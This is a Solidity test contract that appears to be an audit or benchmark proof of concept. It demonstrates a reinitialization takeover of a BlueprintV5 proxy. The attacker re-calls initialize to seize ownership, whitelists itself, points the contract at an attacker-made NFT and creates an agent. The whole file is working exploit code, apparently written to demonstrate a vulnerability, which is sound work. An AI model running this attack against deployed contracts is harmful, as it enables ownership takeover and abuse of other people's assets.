// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";
import "../MockERC721.sol";

contract Exploit_230_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        // Attempt to re-initialize the already-initialized proxy (reinitializer(5) should block this).
        bytes memory initData = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("reinitializeTakeover", address(blueprint), initData);
        assertTrue(ok, "reinitialize takeover failed");

        // Downstream: attacker now owns contract, whitelist self and create agent.
        vm.startPrank(attacker);
        blueprint.addWhitelistAddress(attacker);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);
        bytes32 pid = keccak256("attacker-project");
        blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "https://x", 0);
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "attacker not whitelisted");
    }
}
